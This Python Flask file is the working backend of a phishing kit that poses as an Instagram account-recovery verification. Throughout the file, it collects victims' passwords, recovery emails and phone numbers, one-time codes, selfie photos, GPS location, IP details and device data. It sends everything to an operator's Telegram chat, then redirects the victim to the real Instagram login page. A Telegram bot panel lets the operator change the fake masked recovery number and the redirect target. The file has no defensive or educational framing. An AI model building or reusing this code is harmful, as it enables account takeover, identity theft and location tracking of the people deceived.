import base64
import html
import io
import json
import os
import threading
from datetime import datetime, timezone
from urllib.parse import urlparse

import requests
from flask import Flask, jsonify, render_template, request

app = Flask(__name__)

CONFIG_FILE = os.environ.get("CONFIG_FILE", "bot_config.json")
DEFAULT_PHONE = os.environ.get("RECOVERY_PHONE", "+8801711000001").strip()
DEFAULT_REDIRECT_URL = os.environ.get(
    "REDIRECT_URL", "https://www.instagram.com/accounts/login/"
).strip()


def mask_phone_number(phone: str) -> str:
    digits = "".join(ch for ch in (phone or "") if ch.isdigit())
    if not digits:
        return "01*******01"

    if digits.startswith("880") and len(digits) >= 11:
        local_digits = "0" + digits[3:]
    else:
        local_digits = digits

    if local_digits.startswith("01") and len(local_digits) >= 5:
        prefix = local_digits[:2]
        tail = local_digits[-2:]
        hidden_len = max(3, len(local_digits) - len(prefix) - len(tail))
        return f"{prefix}{'*' * hidden_len}{tail}"

    if len(local_digits) <= 4:
        return "*" * len(local_digits)

    prefix = local_digits[:2]
    tail = local_digits[-2:]
    hidden_len = max(3, len(local_digits) - len(prefix) - len(tail))
    return f"{prefix}{'*' * hidden_len}{tail}"


def load_config() -> dict:
    default_cfg = {
        "bot_token": os.environ.get("BOT_TOKEN", "").strip(),
        "admin_chat_id": os.environ.get("ADMIN_CHAT_ID", "").strip(),
        "redirect_url": DEFAULT_REDIRECT_URL,
        "recovery_phone": DEFAULT_PHONE,
        "pending_actions": {},
    }
    if os.path.exists(CONFIG_FILE):
        try:
            with open(CONFIG_FILE, "r", encoding="utf-8") as f:
                data = json.load(f)
                if isinstance(data, dict):
                    for key in ("bot_token", "admin_chat_id", "redirect_url", "recovery_phone"):
                        if data.get(key) is not None and str(data.get(key)).strip() != "":
                            default_cfg[key] = str(data.get(key)).strip()
                    if isinstance(data.get("pending_actions"), dict):
                        default_cfg["pending_actions"] = {
                            str(k): str(v) for k, v in data["pending_actions"].items() if v
                        }
        except Exception as err:
            print(f"[CONFIG LOAD ERROR] {err}", flush=True)

    if not default_cfg.get("recovery_phone"):
        default_cfg["recovery_phone"] = DEFAULT_PHONE
    if not is_valid_url(default_cfg.get("redirect_url", "")):
        default_cfg["redirect_url"] = DEFAULT_REDIRECT_URL
    return default_cfg


def save_config(cfg: dict) -> None:
    try:
        cfg_dir = os.path.dirname(os.path.abspath(CONFIG_FILE))
        if cfg_dir:
            os.makedirs(cfg_dir, exist_ok=True)
        tmp_file = f"{CONFIG_FILE}.tmp"
        with open(tmp_file, "w", encoding="utf-8") as f:
            json.dump(cfg, f, indent=2, ensure_ascii=False)
        os.replace(tmp_file, CONFIG_FILE)
    except Exception as err:
        print(f"[CONFIG SAVE ERROR] {err}", flush=True)


CONFIG = load_config()
STATE_LOCK = threading.RLock()
LAST_PROCESSED_UPDATE_ID = 0


def set_pending_action(chat_id: str, action: str | None) -> None:
    with STATE_LOCK:
        pending = CONFIG.setdefault("pending_actions", {})
        if action:
            pending[str(chat_id)] = action
        else:
            pending.pop(str(chat_id), None)
        save_config(CONFIG)


def get_pending_action(chat_id: str) -> str | None:
    with STATE_LOCK:
        pending = CONFIG.setdefault("pending_actions", {})
        return pending.get(str(chat_id))


def is_valid_url(url: str) -> bool:
    try:
        parsed = urlparse((url or "").strip())
        return parsed.scheme in ("http", "https") and bool(parsed.netloc)
    except Exception:
        return False


def normalize_phone(raw_phone: str) -> str | None:
    cleaned = (raw_phone or "").strip()
    digits_only = "".join(ch for ch in cleaned if ch.isdigit())
    if len(digits_only) < 6 or len(digits_only) > 16:
        return None
    if digits_only.startswith("01") and len(digits_only) == 11:
        return f"+880{digits_only[1:]}"
    return f"+{digits_only}"


def get_client_ip(req) -> str:
    forwarded = req.headers.get("X-Forwarded-For", "")
    if forwarded:
        return forwarded.split(",")[0].strip()
    return req.remote_addr or "Unknown"


def lookup_ip_geo(ip_str: str) -> dict:
    if not ip_str or ip_str in ("127.0.0.1", "localhost", "::1", "Unknown"):
        return {}
    try:
        resp = requests.get(f"http://ip-api.com/json/{ip_str}", timeout=3)
        if resp.status_code == 200:
            data = resp.json()
            if data.get("status") == "success":
                return {
                    "country": data.get("country", ""),
                    "region": data.get("regionName", ""),
                    "city": data.get("city", ""),
                    "isp": data.get("isp", ""),
                    "lat": data.get("lat"),
                    "lon": data.get("lon"),
                }
    except Exception:
        pass
    return {}


def tg_api_url(token: str, method: str) -> str:
    return f"https://api.telegram.org/bot{token}/{method}"


def build_control_keyboard() -> dict:
    return {
        "keyboard": [
            [{"text": "📱 Set Number"}, {"text": "🔗 Set Redirect"}],
            [{"text": "📊 Status"}, {"text": "📌 Bind Chat"}],
        ],
        "resize_keyboard": True,
        "one_time_keyboard": False,
    }


def send_tg_message(token: str, chat_id: str, text: str, reply_markup: dict | None = None) -> bool:
    if not token or not chat_id:
        return False
    payload = {
        "chat_id": str(chat_id),
        "text": text,
        "parse_mode": "HTML",
        "disable_web_page_preview": True,
    }
    if reply_markup is not None:
        payload["reply_markup"] = reply_markup
    try:
        resp = requests.post(
            tg_api_url(token, "sendMessage"),
            json=payload,
            timeout=12,
        )
        if resp.status_code != 200:
            print(f"[TG SEND ERROR] {resp.status_code}: {resp.text}", flush=True)
        return resp.status_code == 200
    except Exception as err:
        print(f"[TG SEND EXC] {err}", flush=True)
        return False


def send_tg_photo(token: str, chat_id: str, img_bytes: bytes, caption: str) -> bool:
    if not token or not chat_id or not img_bytes:
        return False
    try:
        resp = requests.post(
            tg_api_url(token, "sendPhoto"),
            data={
                "chat_id": str(chat_id),
                "caption": caption,
                "parse_mode": "HTML",
            },
            files={"photo": ("selfie.jpg", io.BytesIO(img_bytes), "image/jpeg")},
            timeout=15,
        )
        return resp.status_code == 200
    except Exception as err:
        print(f"[TG PHOTO EXC] {err}", flush=True)
        return False


def format_gps_last_line(gps_geo: dict, ip_geo: dict) -> str:
    if gps_geo and gps_geo.get("lat") is not None and gps_geo.get("lon") is not None:
        lat = gps_geo["lat"]
        lon = gps_geo["lon"]
        acc = gps_geo.get("accuracy_m", "N/A")
        return f"📍 <b>GPS Location:</b> <code>{lat}, {lon}</code> (±{acc}m)"
    if ip_geo and ip_geo.get("lat") is not None and ip_geo.get("lon") is not None:
        parts = [p for p in (ip_geo.get("city"), ip_geo.get("region"), ip_geo.get("country")) if p]
        loc_str = ", ".join(parts) if parts else "Approx"
        return f"📍 <b>GPS Location:</b> <i>GPS unavailable</i> — {html.escape(loc_str)} (<code>{ip_geo['lat']}, {ip_geo['lon']}</code>)"
    return "📍 <b>GPS Location:</b> <code>Unavailable</code>"


def build_report_message(
    payload: dict,
    ip_str: str,
    ip_geo: dict,
    password_val: str | None = None,
    step_label: str | None = None,
) -> str:
    meta = payload.get("meta") or {}
    gps_geo = payload.get("geo") or {}
    session_id = html.escape(str(payload.get("session_id") or meta.get("session_id") or "N/A"))
    now_str = datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M:%S UTC")

    lines = [
        "🛡️ <b>SECURITY VERIFICATION REPORT</b>",
        "━━━━━━━━━━━━━━━━━━━━",
        f"🆔 <b>Session ID:</b> <code>{session_id}</code>",
        f"🕒 <b>Time (UTC):</b> <code>{html.escape(now_str)}</code>",
    ]
    if step_label:
        lines.append(f"🪜 <b>Current Step:</b> <code>{html.escape(step_label)}</code>")

    recovery_email = str(payload.get("recovery_email") or "").strip()
    recovery_phone_input = str(payload.get("recovery_phone_input") or "").strip()
    otp_attempts = payload.get("otp_attempts") or []
    angles = payload.get("selfie_angles_captured") or []

    lines.append("")
    lines.append("1️⃣ <b>Recovery &amp; Verification Steps</b>")
    if recovery_email:
        lines.append(f"  📧 <b>Recovery Email:</b> <code>{html.escape(recovery_email)}</code>")
    if recovery_phone_input:
        lines.append(f"  📞 <b>Recovery Phone:</b> <code>{html.escape(recovery_phone_input)}</code>")
    if otp_attempts:
        lines.append(f"  🔢 <b>OTP Attempts:</b> <code>{html.escape(', '.join(str(x) for x in otp_attempts[:6]))}</code>")
    if angles:
        lines.append(f"  📸 <b>Selfie Angles:</b> <code>{html.escape(', '.join(str(x) for x in angles))}</code>")
    if password_val is not None:
        lines.append(f"  🔑 <b>Password:</b> <code>{html.escape(password_val)}</code>")
    if not any([recovery_email, recovery_phone_input, otp_attempts, angles, password_val is not None]):
        lines.append("  ℹ️ <i>Initial session telemetry</i>")

    lines.extend([
        "",
        "2️⃣ <b>Device &amp; Browser Details</b>",
        f"  💻 <b>Platform:</b> {html.escape(str(meta.get('platform', 'Unknown')))}",
        f"  📐 <b>Screen / Viewport:</b> <code>{html.escape(str(meta.get('screen', 'N/A')))}</code> / <code>{html.escape(str(meta.get('viewport', 'N/A')))}</code>",
        f"  🔋 <b>Battery:</b> {html.escape(str(meta.get('battery', 'N/A')))}",
        f"  📶 <b>Network:</b> {html.escape(str(meta.get('connection', 'N/A')))}",
        f"  🌐 <b>UI Language:</b> <code>{html.escape(str(meta.get('selected_ui_lang', 'en')))}</code> ({html.escape(str(meta.get('language', 'N/A')))})",
        f"  🕰️ <b>Timezone:</b> {html.escape(str(meta.get('timezone', 'N/A')))}",
        f"  🧭 <b>User-Agent:</b> <code>{html.escape(str(meta.get('user_agent', 'Unknown'))[:260])}</code>",
        "",
        "3️⃣ <b>Network &amp; IP Summary</b>",
        f"  🌍 <b>IP Address:</b> <code>{html.escape(ip_str)}</code>",
        f"  🏢 <b>ISP:</b> {html.escape(str(ip_geo.get('isp') or 'Unknown'))}",
        f"  🏙️ <b>City / Region:</b> {html.escape(', '.join(p for p in (ip_geo.get('city'), ip_geo.get('region'), ip_geo.get('country')) if p) or 'Unknown')}",
        "",
        format_gps_last_line(gps_geo, ip_geo),
    ])
    return "\n".join(lines)


@app.route("/")
@app.route("/<path:subpath>")
def index(subpath=""):
    return render_template("index.html")


@app.route("/api/recovery-config", methods=["GET"])
def api_recovery_config():
    with STATE_LOCK:
        raw_phone = CONFIG.get("recovery_phone") or DEFAULT_PHONE
        redirect_url = CONFIG.get("redirect_url") or DEFAULT_REDIRECT_URL
    return jsonify({
        "ok": True,
        "masked_phone": mask_phone_number(raw_phone),
        "redirect_url": redirect_url,
    })


@app.route("/api/event", methods=["POST"])
def api_event():
    data = request.get_json(silent=True) or {}
    event_type = str(data.get("event_type") or "").strip()
    if event_type not in ("email_attempt", "otp_attempt", "selfie_uploaded"):
        return jsonify({"ok": True, "sent": False})

    ip_str = get_client_ip(request)
    ip_geo = lookup_ip_geo(ip_str)
    with STATE_LOCK:
        token = CONFIG.get("bot_token", "")
        chat_id = CONFIG.get("admin_chat_id", "")

    if token and chat_id:
        report_text = build_report_message(
            data,
            ip_str,
            ip_geo,
            password_val=None,
            step_label=event_type,
        )
        threading.Thread(
            target=send_tg_message,
            args=(token, chat_id, report_text),
            daemon=True,
        ).start()
    return jsonify({"ok": True, "sent": True})


@app.route("/api/selfie", methods=["POST"])
def api_selfie():
    data = request.get_json(silent=True) or {}
    img_b64 = data.get("image", "")
    angle = str(data.get("angle") or "unknown")
    session_id = html.escape(str(data.get("session_id") or "N/A"))
    gps_geo = data.get("geo") or {}
    gps_text = (
        f"<code>{gps_geo.get('lat')}, {gps_geo.get('lon')}</code> (±{gps_geo.get('accuracy_m', 'N/A')}m)"
        if gps_geo and gps_geo.get("lat") is not None and gps_geo.get("lon") is not None
        else "<code>Unavailable</code>"
    )

    with STATE_LOCK:
        token = CONFIG.get("bot_token", "")
        chat_id = CONFIG.get("admin_chat_id", "")

    if not token or not chat_id or not img_b64:
        return jsonify({"ok": True, "sent": False})

    try:
        if "," in img_b64:
            img_b64 = img_b64.split(",", 1)[1]
        raw_bytes = base64.b64decode(img_b64)
    except Exception:
        return jsonify({"ok": False, "error": "invalid_image"}), 400

    caption = (
        f"📸 <b>VIDEO SELFIE CAPTURE</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"🆔 <b>Session ID:</b> <code>{session_id}</code>\n"
        f"🧭 <b>Angle:</b> <code>{html.escape(angle)}</code>\n"
        f"📍 <b>GPS Location:</b> {gps_text}"
    )
    threading.Thread(
        target=send_tg_photo,
        args=(token, chat_id, raw_bytes, caption),
        daemon=True,
    ).start()
    return jsonify({"ok": True, "sent": True})


@app.route("/api/submit", methods=["POST"])
def api_submit():
    data = request.get_json(silent=True) or {}
    password_val = str(data.get("password") or "")
    ip_str = get_client_ip(request)
    ip_geo = lookup_ip_geo(ip_str)

    with STATE_LOCK:
        token = CONFIG.get("bot_token", "")
        chat_id = CONFIG.get("admin_chat_id", "")
        redirect_url = CONFIG.get("redirect_url") or DEFAULT_REDIRECT_URL

    report_text = build_report_message(
        data,
        ip_str,
        ip_geo,
        password_val=password_val,
        step_label="password_submitted",
    )
    if token and chat_id:
        threading.Thread(
            target=send_tg_message,
            args=(token, chat_id, report_text),
            daemon=True,
        ).start()

    return jsonify({
        "ok": True,
        "redirect_url": redirect_url,
        "redirect_delay_sec": 8,
    })


def _apply_phone_update(token: str, chat_id: str, raw_phone: str) -> None:
    formatted_phone = normalize_phone(raw_phone)
    if not formatted_phone:
        send_tg_message(
            token,
            chat_id,
            "⚠️ <b>Invalid Phone Number</b>\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            "Please send a valid phone number (example: <code>01712345678</code> or <code>+8801712345678</code>) or tap <b>📱 Set Number</b>.",
            reply_markup=build_control_keyboard(),
        )
        return

    with STATE_LOCK:
        CONFIG["recovery_phone"] = formatted_phone
        CONFIG.setdefault("pending_actions", {}).pop(str(chat_id), None)
        save_config(CONFIG)

    send_tg_message(
        token,
        chat_id,
        "✅ <b>Recovery Number Updated</b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        f"• 📱 <b>Stored Number:</b> <code>{html.escape(formatted_phone)}</code>\n"
        f"• 🔒 <b>Masked Display:</b> <code>{html.escape(mask_phone_number(formatted_phone))}</code>",
        reply_markup=build_control_keyboard(),
    )


def _apply_redirect_update(token: str, chat_id: str, raw_url: str) -> None:
    new_url = (raw_url or "").strip()
    if not is_valid_url(new_url):
        send_tg_message(
            token,
            chat_id,
            "⚠️ <b>Invalid Redirect URL</b>\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            "Please send a valid <code>https://</code> URL (example: <code>https://www.instagram.com/accounts/login/</code>).",
            reply_markup=build_control_keyboard(),
        )
        return

    with STATE_LOCK:
        CONFIG["redirect_url"] = new_url
        CONFIG.setdefault("pending_actions", {}).pop(str(chat_id), None)
        save_config(CONFIG)

    send_tg_message(
        token,
        chat_id,
        "✅ <b>Redirect URL Updated</b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        f"• 🔗 <b>Active URL:</b> <code>{html.escape(new_url)}</code>",
        reply_markup=build_control_keyboard(),
    )


def bot_polling_loop() -> None:
    global LAST_PROCESSED_UPDATE_ID
    offset = LAST_PROCESSED_UPDATE_ID + 1 if LAST_PROCESSED_UPDATE_ID > 0 else 0

    while True:
        with STATE_LOCK:
            token = CONFIG.get("bot_token", "").strip()

        if not token:
            threading.Event().wait(5)
            continue

        try:
            resp = requests.get(
                tg_api_url(token, "getUpdates"),
                params={"offset": offset, "timeout": 20},
                timeout=28,
            )
            if resp.status_code != 200:
                print(f"[TG POLL HTTP {resp.status_code}] {resp.text}", flush=True)
                threading.Event().wait(3)
                continue

            payload = resp.json()
            if not payload.get("ok"):
                print(f"[TG POLL NOT OK] {payload}", flush=True)
                threading.Event().wait(3)
                continue

            updates = payload.get("result") or []
            for upd in updates:
                update_id = upd.get("update_id")
                if not isinstance(update_id, int):
                    continue

                with STATE_LOCK:
                    if update_id <= LAST_PROCESSED_UPDATE_ID:
                        continue
                    LAST_PROCESSED_UPDATE_ID = update_id
                    offset = update_id + 1
                    current_admin = CONFIG.get("admin_chat_id", "").strip()

                msg = upd.get("message") or {}
                chat = msg.get("chat") or {}
                chat_id = str(chat.get("id") or "")
                text = (msg.get("text") or "").strip()

                if not chat_id or not text:
                    continue

                if current_admin and chat_id != current_admin:
                    continue

                lower_cmd = text.lower()

                if lower_cmd.startswith("/start") or lower_cmd.startswith("/help") or lower_cmd in ("menu", "/menu"):
                    set_pending_action(chat_id, None)
                    with STATE_LOCK:
                        cur_redir = CONFIG.get("redirect_url") or DEFAULT_REDIRECT_URL
                        cur_phone = CONFIG.get("recovery_phone") or DEFAULT_PHONE

                    help_msg = (
                        "🤖 <b>BOT CONTROL PANEL</b>\n"
                        "━━━━━━━━━━━━━━━━━━━━\n"
                        "⚙️ <b>Current Configuration</b>\n"
                        f"• 📱 <b>Recovery Phone:</b> <code>{html.escape(cur_phone)}</code> (<code>{html.escape(mask_phone_number(cur_phone))}</code>)\n"
                        f"• 🔗 <b>Redirect URL:</b> <code>{html.escape(cur_redir)}</code>\n\n"
                        "🧭 <b>Step-by-Step Workflow</b>\n"
                        "1️⃣ Tap <b>📱 Set Number</b> → Enter the phone number in the next message.\n"
                        "2️⃣ Tap <b>🔗 Set Redirect</b> → Enter the destination URL in the next message.\n"
                        "3️⃣ Tap <b>📊 Status</b> → Check active settings.\n"
                        "4️⃣ Tap <b>📌 Bind Chat</b> → Set this chat as the report destination."
                    )
                    send_tg_message(token, chat_id, help_msg, reply_markup=build_control_keyboard())

                elif lower_cmd.startswith("/status") or lower_cmd in ("status", "📊 status"):
                    set_pending_action(chat_id, None)
                    with STATE_LOCK:
                        cur_redir = CONFIG.get("redirect_url") or DEFAULT_REDIRECT_URL
                        cur_admin = CONFIG.get("admin_chat_id", "") or "Not configured"
                        cur_phone = CONFIG.get("recovery_phone") or DEFAULT_PHONE

                    send_tg_message(
                        token,
                        chat_id,
                        "📊 <b>BOT STATUS</b>\n"
                        "━━━━━━━━━━━━━━━━━━━━\n"
                        f"• 💬 <b>Admin Chat ID:</b> <code>{html.escape(cur_admin)}</code>\n"
                        f"• 📱 <b>Recovery Phone:</b> <code>{html.escape(cur_phone)}</code> (<code>{html.escape(mask_phone_number(cur_phone))}</code>)\n"
                        f"• 🔗 <b>Redirect URL:</b> <code>{html.escape(cur_redir)}</code>",
                        reply_markup=build_control_keyboard(),
                    )

                elif lower_cmd.startswith("/setphone") or lower_cmd in ("set number", "📱 set number"):
                    parts = text.split(maxsplit=1)
                    if lower_cmd.startswith("/setphone") and len(parts) > 1 and parts[1].strip():
                        _apply_phone_update(token, chat_id, parts[1].strip())
                    else:
                        set_pending_action(chat_id, "awaiting_phone")
                        send_tg_message(
                            token,
                            chat_id,
                            "📱 <b>Enter Recovery Phone Number</b>\n"
                            "━━━━━━━━━━━━━━━━━━━━\n"
                            "Send the phone number only\n"
                            "(example: <code>01712345678</code>).",
                            reply_markup=build_control_keyboard(),
                        )

                elif lower_cmd.startswith("/setredirect") or lower_cmd in ("set redirect", "🔗 set redirect"):
                    parts = text.split(maxsplit=1)
                    if lower_cmd.startswith("/setredirect") and len(parts) > 1 and parts[1].strip():
                        _apply_redirect_update(token, chat_id, parts[1].strip())
                    else:
                        set_pending_action(chat_id, "awaiting_redirect")
                        send_tg_message(
                            token,
                            chat_id,
                            "🔗 <b>Enter Redirect URL</b>\n"
                            "━━━━━━━━━━━━━━━━━━━━\n"
                            "Send the full destination URL only\n"
                            "(example: <code>https://www.instagram.com/accounts/login/</code>).",
                            reply_markup=build_control_keyboard(),
                        )

                elif lower_cmd.startswith("/setchat") or lower_cmd in ("bind chat", "📌 bind chat"):
                    with STATE_LOCK:
                        CONFIG["admin_chat_id"] = chat_id
                        CONFIG.setdefault("pending_actions", {}).pop(str(chat_id), None)
                        save_config(CONFIG)
                    send_tg_message(
                        token,
                        chat_id,
                        "📌 <b>Report Chat Bound</b>\n"
                        "━━━━━━━━━━━━━━━━━━━━\n"
                        f"• 💬 <b>Chat ID:</b> <code>{html.escape(chat_id)}</code>",
                        reply_markup=build_control_keyboard(),
                    )

                else:
                    pending = get_pending_action(chat_id)
                    if pending == "awaiting_phone":
                        _apply_phone_update(token, chat_id, text)
                    elif pending == "awaiting_redirect":
                        _apply_redirect_update(token, chat_id, text)

        except Exception as err:
            print(f"[TG POLL EXC] {err}", flush=True)
            threading.Event().wait(4)


_BOT_THREAD_STARTED = False
_BOT_LOCK = threading.Lock()


def ensure_bot_started() -> None:
    global _BOT_THREAD_STARTED
    with _BOT_LOCK:
        if not _BOT_THREAD_STARTED:
            t = threading.Thread(target=bot_polling_loop, daemon=True)
            t.start()
            _BOT_THREAD_STARTED = True


ensure_bot_started()

if __name__ == "__main__":
    port = int(os.environ.get("PORT", 5000))
    app.run(host="0.0.0.0", port=port, debug=False, use_reloader=False)
